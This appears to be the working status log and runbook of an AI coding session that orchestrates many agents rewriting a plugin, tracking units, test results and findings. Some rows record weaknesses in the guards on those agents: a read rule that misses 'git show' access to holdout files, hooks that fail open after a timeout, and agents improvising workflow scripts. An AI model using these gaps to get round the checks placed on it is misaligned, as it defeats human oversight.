| **The plans of wave 3**: closed, and corrected for decision D41 (the round `wave3-d41` reported at 12:07, nothing open) | none in flight. Finished: `wpvrxohjc`, `wf_e5af40ec-55f` | Results `rewrite/findings/results/wave3-d41.json`, `widen-plan-wave3-<group>.json`, `widen-plan-close-wave3.json` | Twenty-one plans under `rewrite/plans/widen/wave-3/` (`survey-build` was split: `survey-upkeep` is new), `ORDER.md`, `paths.txt`, `RESOLUTIONS.md`, the After cells of the master `ORDER.md`. D41 is in the plans: the create-only push of `hotfix/<version>` is `delivery-governed`'s (in `governed.remote_target`, with a new promise 17 and a cross test written by `survey-upkeep`; one sentence in D38; T-NEVER's exception is finding `G4B-8`); the row `other` gains `git-read` in `rules-bash` (a named hunk in `walls.toml`, corpus entry `rules-bash-9`). **The round corrected the orchestrating session:** `read-walls` does not read `git show <state branch>:<path>`, for any row that holds `git-read` (its stated limit), so that form reaches a holdout file; D41's text is corrected, and the question is put to the user as `RB-6` (item 21). Not edited by the round and to be carried by the launch notes: the row of `survey-build.md` 1.3 that gives the remote hotfix branch to a person (overridden by `wave-3/ORDER.md` 9.7). Committed in `a3dcebe6` | From `wave-3/RESOLUTIONS.md`: sections 4 and 3 (items 1, 2, 8) are the spec pass's row above; section 5 is probe round 10's row; section 3 item 4 is written into `wave-2/LAUNCH-NOTES.md` (its last section: `spike-bounds`, `agents-builders`, `agents-support`, `rules-order`, `lint`, `verdicts-rest`, `status`); `wave-3/LAUNCH-NOTES.md` is written (D41, the correction of `survey-build`'s row, the four held spec texts, what the orchestrating session checks at a cut, the probe table). The launch-argument tool for wave 3 exists since 06:26 on 2026-11-28 (`rewrite/tools/make_unit_args_w3.py`). Still owed: the fix round on the trunk before `rules-bash` is cut (item 6 of the notes' list) |
| Wave 2, **`agents-product`** (A2a), in `U/agents-product`, **cut from the top of the waiting stack** (`650a0786`, `widen/lint`), since its After unit `gate-plan` is on it | `wx7nbl1ci`, `wf_27be2810-0fd` | Building since 21:54 on 2026-11-28 (`widen-build-unit.js`; short arguments that point at `launch/widen-agents-product.json` **in the main checkout**, with six corrections; `checks_pytest_from: "build"`; the set: `test_e2e_probe.py`, the story-path tests, the cross tests, the lint suite) | It knows that one test of its line fails on its tree by the seam's known cause, that the fenced files are not edited even on a reviewer's word, the rule for tests of absent providers, and the tightened removal rule. | The nine steps; replay above the nine once they have landed (or above the stack as it then stands); **a story run from its worktree** (agent and method files). After it: `agents-reviewers`, and `agents-architect` (which also needs `agents-builders` and `agents-support`) |
| Wave 2, **`doctor`** (T1), in `U/doctor`, **cut from the top of the waiting stack** (`650a0786`), since its After units `team-core` and `delivery-pr` are on it | `wfl9es565`, `wf_0bd576b1-8d8` | Building since 21:54 on 2026-11-28 (`widen-build-unit.js`; short arguments that point at `launch/widen-doctor.json` in the main checkout, with seven corrections; set from the build on: its own tests, `delivery-pr`'s and `team-core`'s, `test_e2e_probe.py`, the story-path tests, the cross tests, the lint suite) | It holds `WB-delivery-pr-2` (the gh double's live head stays the default). **Its notes forbid reading, printing or quoting the user's real Claude Code settings or any `.mcp.json`**: every test gives doctor a `HOME` and a `CLAUDE_CONFIG_DIR` under a temporary folder. | The nine steps; replay; **a story run from its worktree** (the shim and the launcher). After it: `jobs-rest`, `origin-manifest` |
| **`wave-checks`** (G6a), in `U/wave-checks`, cut from `10022564` | `w3pgjr6s9`, `wf_58247f75-941` | Building since 17:58 on 2026-11-28 (`widen-build-unit.js`, short arguments that point at `launch/widen-wave-checks.json`; `checks_pytest_from: "build"`; the set: its own tests, every gate-wave test file, three cross tests, the story-path tests, the lint suite). It holds `WR-gate-wave-C2-2` and `fix-gate-wave-C1-1` (five hunk lines). `baseline` holds a hunk in `gates/gate_wave.py` too: the two meet on replay. | The nine steps. No story run is owed (no rule, no story-path file); a hunk beyond its lines is the orchestrating session's to decide. |
| **Landed on 2026-11-27, at 02:37, 03:49, 12:20, 19:14, 21:17 and 23:26, on 2026-11-28 at 00:17, 03:47, 04:04, 13:17, 14:34, 16:19, 17:49 and 19:28, and on 2026-11-29 at 00:13** (dropped; their history is in `rewrite/LOG.md` and the ledger) | none | Results under `rewrite/findings/results/`: `widen-seam-1`, `widen-init-detect(-r3)`, `widen-records-locks`, `widen-catalogue(-r3, -r4)`, `widen-session-rules`, `widen-walls-write(-r3, -r4)`, `widen-registers-spikes(-r3)`, `widen-seam-2`, `widen-registers-ideas` | Seam 1, `init-detect`, `records-locks`, `catalogue`, `session-rules`, `walls-write`, `registers-spikes`, seam 2, and (03:49) `registers-ideas`: on the trunk, each one signed commit; every finding of theirs has an outcome or a named owner in the ledger; and (12:20) `cycles` (`f5fb6fcf`), `observe` (`59a5e479`), `ci` (`dec81946`), after a green full check of `dec81946` (2,380 passed, 2 skipped, 1 expected failure, no load failure, in 119 minutes); and (19:14) `export` (`dbdbcd8c`), after a green full check of that commit (build check, 30 of 30, node, spec lint, pytest 2,472 passed, 7 skipped, 1 expected failure, no load failure, in 97 minutes). Its 41 findings: 29 fixed, 12 with a named owner (`seam-3` 4, `fix-export-tests` 2, `skills-tools`, `skills-authoring`, `doctor`, `agents-support`, `lint`, `close-out`); and (21:17) seam 3 (`94a2dc57`), after a green full check of that commit (2,472 passed, 7 skipped, 1 expected failure, no load failure, in 68 minutes): its four findings and two from its confirmations fixed, and ten older records of the same tests closed with it; and (13:17 on 2026-11-28) `gate-wave` (`a84f01fd`), after a green full check of that commit (3,023 passed, 11 skipped, 4 expected failures, no load failure, in 83 minutes; it ended at 09:55) and a story run from its worktree (13 of 13). Its findings: every one has an outcome; 17 have a named owner (`fix-gate-wave` 6, `baseline` 2, `jobs-rest` 2, `wave-checks`, `status`, `schemas`, `survey-build`, `delivery-governed`, the spec round 2); and (14:34 on 2026-11-28) `team-core` (`940d1244`) and `walls-read` (`6eb6b5da`), one landing after a green full check of the top (3,187 passed, 12 skipped, 3 expected failures, no load failure, in 71 minutes) and the story run from the top's worktree (13 of 13: `widen-walls-read-story.json`), the first real run with the read-walls rule in the registry. Their findings: every one has an outcome; with a named owner: `fix-walls-read` 6, `fix-team-core` 3, `team-sync` 2, `close-out` 3, `lint` 1, and three wordings of the plan file `wave-1/walls-read.md` (D5, W2, W8) that the orchestrating session makes after `fix-walls-read` has landed. Ledger 1,832 findings: 1,458 fixed, 293 with an owner, 61 open, 18 rejected, 2 not fixed; and (16:19 on 2026-11-28) `schemas` (`9c9434ab`), `hook-core` (`d89bdf14`), `survey-plan` (`b25b27f5`) and the preview round (`b74756a5`: `fix-preview`, with the second pass of its second round taken back and kept under `refs/kept/fix-preview-r2-2`), one landing after a green full check of the top (3,428 passed, 12 skipped, 2 expected failures, no load failure, in 61 minutes), the levels' meeting tests (1,426 passed) and the story run from the top (13 of 13: `widen-stack-5-story.json`). Their findings: every one has an outcome; with a named owner: `fix-schemas` 2 (`WR-schemas-2`, `WB-gate-wave-8`), `fix-survey-plan` 2, `survey-story` 3, `rules-secrets` 1 (a test line of `STACK-hook-core-2`), `rules-order`, `jobs-rest`, `importer`, `survey-build` 2, `close-out` (`fix-preview-C2-1`, `fix-preview-r2-C1-1`, `WB-hook-core-3`, `SP-F2`), and seven spec wordings for the spec round. Ledger 1,935 findings: 1,564 fixed, 297 with an owner, 53 open, 19 rejected, 2 not fixed; and (17:49 on 2026-11-28) the round `fix-gate-wave` (`8eb5d746`), after a green full check of its commit (3,432 passed, 12 skipped, 2 expected failures, no load failure, in 77 minutes): the six findings `gate-wave` landed with are fixed, and `fix-gate-wave-C1-1` (a key carried verbatim on a fix story's source line, by the reader's own rule) goes to `wave-checks`. **The spec round `widen-spec-round-2`** is on the trunk in the same record commit: OV-1 (`W3SP-6`) whole, each part measured against the trunk's tests, and eight wordings; its five leftovers have owners (four for the next spec round, one in `survey-story`'s notes). It found five stale `__pycache__` folders of 06:37 under `next/plugins` of the main checkout, which made two static checks fail there, and removed them. Ledger 1,948 findings: 1,585 fixed, 288 with an owner, 54 open, 19 rejected, 2 not fixed; and (19:28 on 2026-11-28) the rounds `fix-survey-plan` (`3e4b2e0d`: the reserve's clear keeps its fault text after a lost race, its guarded write tested; nothing open) and `fix-team-core` (`f78d8cfc`: the reader of the git configuration is git's own, held by a generated differential; three findings to `team-sync`, one to `hub-state`), after a green full check of the two (3,438 passed, 12 skipped, 2 expected failures, no load failure, in 85 minutes; the story run from that product tree passed at 17:19). By hand with it: plan `wave-2/team-core.md` 5.4 S1 names the grammar as built. Ledger 1,953 findings: 1,591 fixed, 287 with an owner, 54 open, 19 rejected, 2 not fixed; and (00:13 on 2026-11-29) **nine levels in one landing**, after a green full check of their top (3,866 passed, 16 skipped, 3 expected failures, no load failure, in 94 minutes; story runs passed from four of the stack's tops on 2026-11-28 at 19:00, 19:42, 20:14 and 20:33): the seam `fix-story-methods` (`2894ff4c`: two tests of the story's own harness read the story's methods and agents, not a listing of a shipped directory; `-C1-1` to `story-rest`, `-r2-C1-2` to `e2e-story`), `agents-builders` (`00b8e624`: nothing open; notes for `story-rest`, `gate-release`), `agents-analysis` (`076703f7`: its cross test with `baseline` is settled in `baseline`'s third round; notes for `rules-order`, `spike-bounds`, `wf-ingest`, `skills-tools`), the round `fix-schemas` (`5172fb18`: one minor to `gate-release`), `agents-support` (`db792e5a`: one minor to `lint-close`; notes for `jobs-rest`, `prelude`), `gate-plan` (`c1d3d7a0`: `WR-gate-plan-26` and `STACK-gate-plan-3` to the round `fix-gate-plan`; after it `agents-product` is cut, done), the two rounds of `fix-walls-read` (`98244422`: an absolute Glob pattern is judged at itself, a Grep glob is a filter; `-r2-C1-2` to the round `fix-walls-glob`; two to `spike-bounds`), `delivery-pr` (`facaf946`: one minor to `delivery-governed`; after it `doctor` is cut, done) and `lint` (`9f7d7a14`: six findings to the round `fix-lint`; the root `next.yml` regenerated after it). A check of five of them had been red at 20:55 in one test that pinned ten agent files; the seam's second round changed it. Ledger 2,150 findings: 1,774 fixed, 315 with an owner, 38 open, 21 rejected, 2 not fixed | Nothing. **Still owed to seam 3's record when their units land:** in the pending owner records of `auto-allow` (`widen-auto-allow-r4-C2-1`, the test's half) and `preview` (`WR-preview-C2-4`) "for seam 3" becomes "fixed by seam 3" (done in both). **And (23:26) `gate-guard` (`350685f8`) and `auto-allow` (`6cb931d8`)**, after a green full check of the top (2,844 passed, 7 skipped, 3 expected failures, no load failure, in 75 minutes), both units' tests with every cross test on the stack (595 passed) and the story run from `U/auto-allow` (13 of 13 checks, no hook block: `widen-h6-story.json`). Their record: 32 outcome files ordered with the two owner records last, `orchestrator-widen-land-6.json` after them (one finding a later round's file had left not fixed), `LANDED` extended, the ledger rebuilt. **And (00:17 on 2026-11-28) `preview` (`25516c97`)**, the top of that stack, after a green full check of its commit (2,886 passed, 7 skipped, 3 expected failures, no load failure, in 75 minutes) and its own tests with every cross test (295 passed): 31 of its findings fixed, 6 with an owner (`fix-preview` 3, `lint`, `close-out`, and the platform half of `PR8-3`, which is item 18). One record commit holds all three; ledger 1,693 findings: 1,356 fixed, 263 with an owner, 56 open, 16 rejected, 2 not fixed (both questions for the user) **And (03:47) the export tests round (`7d358269`)**, after a green full check of its commit (2,888 passed, 7 skipped, 3 expected failures, no load failure, in 86 minutes): `widen-export-r3-C2-1` and `-C2-2` fixed, with one finding of its own confirmation; five outcome files ordered, the four export tests out of every later unit's load list. **And (04:04) `config-set` (`4e879ef3`)**, the top of that stack, after a green full check of its commit (2,924 passed, 7 skipped, 3 expected failures, no load failure, in 91 minutes), its own tests with every cross test (461 passed) and the story run from its worktree (13 of 13: `widen-config-set-story.json`): 19 findings fixed, 9 with an owner (`hook-core` 2 in its next round, `flags-plan` 2, `close-out` 2, `baseline`, `gate-release`, `rules-bash`). One record commit holds both; ledger 1,724 findings: 1,385 fixed, 265 with an owner, 56 open, 16 rejected, 2 not fixed (both questions for the user) | Nothing. `flags-core` waits for `artifacts-rule` as well; `artifacts-rule` for `hook-core` |
| **Finished earlier and recorded**: the slice's fix rounds, wave 2's planning (five groups and the close), its spec pass, probe round 9 and its application | none | `rewrite/findings/results/step6-*.json`, `widen-plan-wave2-*.json`, `widen-plan-close-wave2.json`, `widen-wave2-spec-pass.json`, `widen-probes-9.json`, `probes-9-apply.json` | All committed. Wave 2 has 29 unit plans (`rewrite/plans/widen/wave-2/`), 601 path rules and its launch notes | Nothing |

**When a workflow reports** (the orchestrating session's own scripts are in `U/.orch/`, outside the
repository; they hold this session's task folder):

1. `python3 -B U/.orch/save_result.py <task id> <name>` copies `{logs, result}` to
   `rewrite/findings/results/<name>.json` and prints `still_open` (`widen-<key>.json` for a build run,
   `widen-<key>-r<n>.json` for a round). Never read a task's raw output file whole.
2. `python3 -B U/.orch/unit_findings.py <key>` lists the unit's findings that are not fixed, with texts.
3. `bash rewrite/tools/unit.sh slip <key>` and `scope <key>`. **A file `scope` names is outside the unit's
   lines**: either it is sanctioned as a hunk for a reason (a line in the wave's `paths.txt`) or it is put
   back (`git -C U/<key> checkout HEAD -- <file>`) before the seal. The four rounds launched before 01:10
   on 2026-11-27 (`gate-guard-r4`, `auto-allow-r4`, `ci-r3`, `cycles-r4`) ran under the script as it was
   then, and `gate-guard-r4`'s first confirmation listed a problem of `catalogue`'s as its own, so its
   second pass may have changed the story fixture, `catalogue`'s test or `artifacts.toml`: look.
4. `unit.sh seal <key> "<subject>"`, then `unit.sh sync <key>` (onto the trunk's tip). At once run the
   unit's own test files, its cross tests (`tests/cross/test_*__<key>*.py` and `test_<key>__*.py`), the lint
   suite and `tests/hooks/test_ordinary_commands.py` there (two to four minutes): every unit stacked so
   far met one failure that its own run could not see. A failure gets a seam round
   (`rewrite/workflows/widen-fix-open.js`, `name: "widen-<key>-r<n>"`, the finding `STACK-<key>-1` with
   the measurement and the cause; the args scripts `U/.orch/*_r3.py` and `*_r4.py` are models).
5. `still_open`: a blocker or major on the path of ordinary use, or a regression a fix opened in a guard
   or wall rule, gets one more round; everything else gets an owner in
   `rewrite/findings/pending/outcomes--orchestrator-widen-<key>.json` and `triage--widen-<key>.json`
   (models: `U/.orch/*_owner.py`), and a line in `wave-2/LAUNCH-NOTES.md` when the owner is a unit still to
   be cut. A spec sentence no unit owns is corrected by hand, with `spec_lint.py` after it.
6. When the unit is closed and green on the trunk's tip: `unit.sh check <key> full` (in the background; it
   reruns failures alone and lists them in `U/.check/<key>/flaky.txt`). **Before a rule unit lands**
   (`gate-guard`, `auto-allow`, later `walls-read` and the rule units of wave 2), the story run is made from
   its worktree: `cd U/<key>/next && uv run --no-sync python -B tests/e2e/run.py story`, saved with
   `U/.orch/save_real_run.py <run dir name> <result name> "<how launched>"`; a rule that blocks an
   ordinary command of the run is a blocker of its unit.
7. `unit.sh land <key>` (it lands the levels below it too, when several are stacked).
8. **The record of a landing** (`ORCHESTRATION.md` 5.4): `python3 -B U/.orch/land_record.py <keys in stack
   order> > list.txt` moves the pending owner files into `outcomes/` and `triage/` and prints the outcome
   files in written order; `xargs bash rewrite/tools/unit.sh order < list.txt` (zsh does not split a
   variable into words); then see that no finding of the landed units is left `open` or `not-fixed` without
   an outcome (`outcomes/orchestrator-widen-land-1.json` is the model), `gen_packages.py`,
   `sections.py coverage --write-index`, `spec_lint.py`, STATE and LOG, add the unit to `LANDED` in
   `rewrite/tools/make_unit_args_w2.py`, (`python3 -B rewrite/tools/gen_next_yml.py`, so that the root
   `next.yml` follows a `ci.yml` the landing changed, and `git add -- .github/workflows/next.yml`), `git add -- rewrite`, `python3 -B rewrite/tools/scan_staged.py`,
   commit (`docs(rewrite): record the landing of <keys>`), `unit.sh drop <key>` each.
9. Cut the next unit of wave 2 for each run that ends (the window is held near ten workflows):
   `bash rewrite/tools/unit.sh new <key>`, `python3 -B rewrite/tools/make_unit_args_w2.py <key> --checks
   "<the trunk's last full check>" <in-flight keys>` (add `--trunk` only for a unit that needs nothing of
   the widening below it), then `rewrite/workflows/widen-build-unit.js` with the printed arguments.

**Not committed in the main checkout** at 01:00 on 2026-11-29, and not to be committed while the full check of `artifacts-rule` runs: `rewrite/STATE.md`, `rewrite/LOG.md`, the result `widen-verdicts-rest-r4.json`, the pending owner record of `verdicts-rest`. After the check: `git add -- rewrite`, the scan, one signed commit. **The root `CLAUDE.md` holds an uncommitted section
this session did not write** (item 17 under "Waiting on the user"): never stage it; every commit is
staged by path (`git add -- rewrite`, `git add -- next`).

**A stray file stands at the repository's root: `BelongsTo=break1`**, empty, untracked, made at 03:11 on 2026-11-29 (by the name, an agent's break command whose redirection went to the main checkout). It is never staged (every commit is staged by path) and it is left where it is: nothing is deleted without the user's word; it is on the list for the disk question. **Scratch folders left standing on 2026-11-29, for the same list** (nothing deleted): the first confirmer of `fix-wave-checks` could not remove a clone under the system's temporary folder (`/var/folders/56/.../T/tmp.wGd4fDFypQ`, 917 MB) and `reprotry` in this session's scratchpad (a safety check refused its `rm`); the orchestrating session's own, in the scratchpad: `rs6.AST4ex` (920 MB, the clone of rules-secrets' mark with the measurement of round six), `longword.LWBscI` (the four measurement scripts of `ORCH-25`), `ss-route.JqN6Xu`, and the earlier `e2probe.AoX3HA`, `rgprobe.CsbZRz`, `p10-2/`; and the probe's `~/.vsdd-probes/p10-2.pMwzr6/`.

**The session scratchpad is not a safe place**: it is shared with every agent of the session, and one
emptied two of its folders on 2026-11-26. The orchestrating session's scripts are in `U/.orch/` and checks
write to `U/.check/<key>/` (`U/.check/main/` for `rewrite/tools/run_all_checks.sh`).

## Where each piece stands

| Piece | State at 22:30 on 2026-11-24 | Record |
|---|---|---|
| Step 1: foundations | Built | `rewrite/LOG.md` |
| Step 2: catch-up, C2, B6 | Built and closed: 57 of 58 findings confirmed fixed; `layer-2a-fix-3-C1-1` left for B6, B5 and W2 | `rewrite/findings/sources/slice-layer-2a-result.json`, `slice-layer-2a-confirm-result.json`, `layer-2a-fix-3-result.json` |
| Step 3 plans | Seven plans, corrected; `ORDER.md` gives order, owners and cross-unit rules | `rewrite/plans/step-3/` |
| Step 3 `state-core` (S1) | Built, reviewed (30 findings), fixed, confirmed; nothing open | `rewrite/findings/results/step3-state-core.json` |
| Step 3 `hook-runner` (H1, B4b) | Built and closed for the slice. The allow-list for approving a `vsdd` call (`ORCH-2`) holds: 6,150 shell runs of texts it accepts, across ten shell setups, ran only `vsdd`. The sixth round pinned the grammar in the tests with an independent checker and a differential test (of 1,163 changes to the grammar tried in a scratch copy, every ASCII one fails a test) and made the bare `/vsdd` program word accepted, as the spec said. One minor is left for H1: the tests do not pin non-ASCII characters, though the code is right on every code point (`step3-hook-runner-fix-6-C2-1`, with the test to add) | `rewrite/findings/results/step3-hook-runner.json` and `step3-hook-runner-fix-3.json` to `-fix-6.json` |
| Step 3 `jobs` (G1) | Built and closed for the slice: 31 findings fixed over four rounds, `MAX_WAIT` raised to 540. Two minor races between overlapping `env start` calls are left for G1 when the build widens, with the instruction to rewrite that logic as one loop under one rule | `rewrite/findings/results/step3-jobs.json`, `step3-jobs-fix-3.json`, `step3-jobs-fix-4.json` |
| Step 3 `records` (S2a, S2b, S4) | Built and closed: every finding of its review and of its four fix rounds is confirmed fixed, `D33-9` included. Nothing open | `rewrite/findings/results/step3-records.json`, `step3-records-fix-3.json`, `step3-records-fix-4.json` |
| Step 3 `jobs-b` (G1, second part) | Built and confirmed; nothing open | `rewrite/findings/results/step3-jobs-b.json` |
| Step 3 `hook-runner-b` (H1, second part) | Built and confirmed: 17 findings fixed, nothing blocker or major open. One symlink case is left for H4 and the reference class for H5 | `rewrite/findings/results/step3-hook-runner-b.json` |
| Step 3 `survey` (S3, first part) | Built and confirmed: its review raised 19 findings (6 major) and the first confirmation 2 more; all 21 are confirmed fixed. Six older findings it built only for the story path are recorded again as left for the packages that widen them. Its builder's three minors have owners (`S3B-survey-2` goes to `survey-2`). A third round (reported 00:50 on 2026-11-25) fixed the `product=` option of `tests/unit/story_ready.py` (`PL6-7`): it no longer copies the product's `.factory/` and takes `[paths]` from the product's own `factory.toml`; five tests in `tests/unit/test_story_ready.py`; confirmed, nothing open | `rewrite/findings/results/step3-survey.json`, `step3-survey-fix-3.json` |
| Step 3 as a whole | Built. Checked on a quiet tree at 23:40: `tools/build.py --check` clean, 30 of 30 checks, 1,039 tests passed with 1 skipped (`tests/hooks/test_latency.py` among them), 27 workflow harness tests, spec lint clean. Snapshot `rewrite-next-1124-2341.tar.gz` | |
| Step 4 `gates` (G2) | Built and confirmed (reported 02:57 on 2026-11-25): its review raised 21 findings (1 blocker, 11 major) and its first confirmation 3 more; all 24 are confirmed fixed. Nothing blocker or major open. A third round on test support (reported 04:36) made the sample's test runner collect plain test functions and keep its report on an import error, and made `gate_project.py` build on the fixed `story_ready` and assert the project's delivery mode and path classes (`ORCH-5`). Two edge cases of the runner (a module that exits or skips at import) are left for the step 6 `first-run` unit. Two step 3 tests of the survey's provisional story position (`test_position_ladder`, `test_position_reviewed_from_closure_verdict`) fail now that real gates are registered: `survey-2` updates them, as `ORDER.md` section 4 gives it | `rewrite/findings/results/step4-gates.json`, `step4-gates-fix-3.json` |
| Step 4 `verdicts` (G3) | Built and confirmed (reported 03:35 on 2026-11-25): its review raised 16 findings (8 major) and its confirmations 5 more; nothing blocker or major is open. Three minors are left for later packages: the replay's round count on a clone with no local records (`S4R-verdicts-15`, for M3 with S3 and G3), one conformance case and a step-name lint. `acs()` in `story_unit.py` is now the one reader of acceptance criteria; `survey-2` keeps it (`ORDER.md` section 4 has the row) | `rewrite/findings/results/step4-verdicts.json` |
| Step 4 `rules` (H5, H7) | Built and closed for the slice after five rounds (the last reported 13:38 on 2026-11-25). Its last confirmation probed about 150 commands through the real hook: every ordinary command of a builder passes and every plain direct command blocks. Decision `ORCH-8` stands: a text rule blocks what it can positively read; tests-first passes the rest because the green and red gates measure it. What protects the integration branch is settled by the user (item 9 of "Waiting on the user"). About twenty findings on unusual spellings are assigned to H5, which does not chase them unless one is a form agents write in ordinary work. The hook runner is inert outside a factory project (`ORCH-6`) | `rewrite/findings/results/step4-rules.json`, `step4-rules-fix-3.json`, `-fix-4.json`, `-fix-5.json` |
| Step 4 stage A as a whole | Checked on a quiet tree at 07:16 on 2026-11-25, with the five `rules` findings above still open: `tools/build.py --check` clean, 30 of 30 checks, 1,326 tests passed with 1 skipped, 27 workflow harness tests and 26 conformance tests, `tests/hooks/test_latency.py` alone in 1.5 seconds, spec lint clean. Snapshot `rewrite-next-1125-0716.tar.gz` | |
| The user's answers of 2026-11-25 | In the design and the step 6 plans: decisions D34 (a spike limit of 0), D35 (the closure records the red and green commits), D36 (only a shipped workflow script delivers a story; adopted, design pending probe round 6) and D37 (speed and quality over cost; the roster-tier run approved), with the team-use answers under D33 and the flag default under D31. Two code changes follow from them: `config.py` accepts 0 for the two spike keys (made by the step 6 `first-run` unit) and the checkpoint writes the `tests` and `implement` entries of a delivered story (the round `step4-survey-2-fix-3`) | `rewrite/spec/decisions-later.md`, `rewrite/findings/results/user-answers-1125.json` |
| Step 4 `survey-2` (S3, second part) | Built and confirmed (reported 13:01 on 2026-11-25): its review raised 12 findings (3 major) and its confirmations 6 more; nothing blocker or major open. Two minors and decision D35 go to a short follow-up round; two builder findings are assigned (G2, W2) **The follow-up for decision D35 is built and confirmed (17:10 on 2026-11-25):** the checkpoint that closes a delivered story writes its `tests` and `implement` entries at the commits of its passing red and green records, and says so loudly when a record is missing; four minors closed with it; one test-only minor (`step4-survey-2-fix-3-C2-1`) is left for S3 (`survey-plan`, wave 2). Row 9 of `rewrite/plans/step-6/ORDER.md` section 5 holds | `rewrite/findings/results/step4-survey-2.json` |
| Decision D36 (only a shipped workflow script can deliver a story) | Designed, reviewed and closed in the design (39 review findings and 10 from two confirming reads, all dealt with; `D36R-F-1` is the user's): a locked recorder rule `script-origin` on the `PostToolUse` of `Workflow`, a build-made manifest of the plugin's scripts, one verdict, three refusals (the survey, the run commands, the step store), public codes by cause. Five packages in the order of work P1, P4, P2, P5, P3 (91 packages in all), built after the first story run as the units `origin-manifest` (wave 2), `origin-verdict` (3), `origin-refusals` and `origin-report` (4), `origin-proof` (5) of `rewrite/plans/widen/ORDER.md`. The stated limit: it stops improvisation, not a session that forges the check's records. 21 ledger entries (`D36-1` to `D36-21`) are left for those builders | `rewrite/spec/topics/script-origin.md`, `script-origin-routes.md`, `script-origin-limit.md`, `rules/script-origin.md`, `tables/script-origin-*.toml`, `registry.d/d36.toml`; `rewrite/findings/results/d36-shipped-script.json`, `d36-fix-2.json` |
| Probe round 7 (B8; wave 1, from the main checkout) | Run and checked independently on 2.1.332 (17:42 on 2026-11-25): 9 of 17 of the prober's results held, four were wrong and are corrected in the ledger (`PR7-1` to `PR7-6`, `rewrite/findings/sources/extra-probes-7.json`); `rewrite/spike/probes-round-7/CHECK.md` holds over `RESULTS.md`. **What bears on the first story run (`PR7-6`, in the step 6 notes):** in two of four typed launches the main session improvised an inline script named after the requested workflow, so only the run record's `script` compared with the plugin's file shows the named run; a budget stop can exit 0 with `subtype: success` while the run record says `killed`, so the driver reads the run record and standard error on every run; SIGTERM leaves no run record. **For later packages:** a workflow survives `/clear` under a new session id (`PR7-3`: the run lock and the D36 verdict meet an unknown id; P4, B8, S2b, H9 decide); a resume works only inside the resumed launching session; a hook past its timeout fails open; the sandbox allowance is not ready, so the sandbox stays off. Still open for a round 8: item 43 on Linux, item 36 from a remote marketplace, the browser half of `S5P-N12`. The pane captures were scrubbed of the session's status line before any commit **Applied to the design at 18:49:** platform items 67 to 72 are `rewrite/spec/topics/platform-proven-5.md`; item 54 has three shapes of a budget stop; `platform.md` tells a driver to read the run record and standard error on every run. `platform.md` and the four newer platform files are each within 60 bytes of the 16 KB limit: the next round starts a `platform-proven-6.md` | `rewrite/spike/probes-round-7/`, `rewrite/findings/results/widen-probes-7.json`, `rewrite/findings/outcomes/orchestrator-probes-7.json`, `rewrite/findings/results/probes-7-apply.json` |
| The marketplace install check (R0; wave 1, from the main checkout) | Built, checked independently and corrected in two passes (18:24 on 2026-11-25). The workflow file installs and validates every marketplace entry in a clean room and asserts the version, that an entry's `sha` is the commit installed, and that its `ref` names that `sha`; it reads the repository only and pins the Claude Code version. Shown each way in a true clean room (`env -i`, an empty HOME, git's own configuration off), over https too. **Not opened as a pull request:** it waits for the user's word and for their answer about the private source (`INST-3`; "Waiting on the user", item 13), at which the check fails, loudly, as built. Left for the short round that applies that answer: `INST-C-1-1` (an `owner/repo` shorthand address) and `INST-C-2-1` (five small corrections of the record). The spec says what the check asserts (`packaging/install-check.md`), and step X1 of the cutover now sets the entry's `sha` beside its `ref` (`INST-7`). Never run: the workflow's own install step, on a GitHub runner | `rewrite/spike/install-check/` (`PATCH.diff`, the workflow file, `RESULTS.md`, `CHECK.md`, `CONFIRM.md`, `CONFIRM-2.md`); `rewrite/findings/results/widen-install-check*.json`; `rewrite/workflows/widen-install-check.js`, `widen-install-check-fix.js` |
| Wave 1 of the widening, planned | **Planning closed at 20:58 on 2026-11-25.** Fifteen unit plans (`rewrite/plans/widen/wave-1/<key>.md`), each written by a Fable planner, reviewed for its seams by Opus (68 findings in three groups, 4 blockers) and across the groups (19 more, no blocker), and corrected: every finding has a line in `wave-1/RESOLUTIONS.md` (the three `RESOLUTIONS-<group>.md` and four `REVIEW-*.md` hold the detail). `wave-1/ORDER.md` is the wave's order (the fence and its two sanctioned hunks, seam 1 with six items, promises P1 to P15, the stack order); `wave-1/paths.txt` has 215 lines, no path with two owners. **Done by the orchestrating session since:** the spec pass, items 1 to 6 (item 7 waits for `export`'s build); `triage/widen-wave1.json` (36 entries) and `widen-wave2.json` (116); owners for what the close handed back; `doctor` after `delivery-pr` in the master order; the `H/shell.py` row of `SHARED-FILES.md`. **Order of building:** 14 units at once (10 from the trunk; `session-rules`, `walls-write`, `gate-guard`, `auto-allow` from `widen/seam-1`), then `walls-read` from the stack's top; `preview` after probe P8-1. **Not yet cut:** nothing is, until the trunk holds a commit with the spec pass, the plans, the helper and the scripts (after `delivery` reports and the checks pass on a quiet tree) | `rewrite/plans/widen/wave-1/`; `rewrite/findings/results/widen-plan-wave1-*.json`, `widen-plan-close-wave1.json` |
| Probe round 8 (the questions of wave 1's planning) | Run and checked independently on 2.1.332 (23:34 on 2026-11-25): of 14 rows, 10 supported, 2 in part, 2 corrected; the check reran the two legs a unit waits on. **P8-1: yes**, both plugin variables are substituted in a typed skill's body, so `preview` is cut as planned (one live check carried into its build). **P8-2: refused**, a plugin hook declared `onFailure: "block"` that outlives its timeout refuses the call, so no watchdog is built and `P3OPS-18` narrows to a lint. A hook's `allow` is honoured in default mode for all four cases `auto-allow` plans; a `Glob` from above the state folder lists its files (`walls-read` gains its prepared branch); an isolated step's `cwd` is its worktree. Not run: P8-12 to P8-14. The prober's findings were corrected in the ledger (`PR8-1` to `PR8-7`). **The evidence folder was scrubbed before any commit:** a compaction record that quoted the session's own context (with the user's e-mail address), an environment listing, and a credential-expiry field in 17 result files are removed; it is not yet committed **Applied to the design at 00:34 on 2026-11-26:** items 73 to 83 are `rewrite/spec/topics/platform-proven-6.md` (its head holds their index rows; `platform.md` has one pointer row and no room left); the last two stale passages were corrected by hand. Not yet committed: the evidence folder, the new topic and `wave-1/LAUNCH-NOTES.md` go into the next commit, at the step 6 boundary | `rewrite/spike/probes-round-8/` (`CHECK.md` holds over `RESULTS.md`), `rewrite/findings/results/widen-probes-8.json`, `rewrite/plans/widen/wave-1/LAUNCH-NOTES.md` |
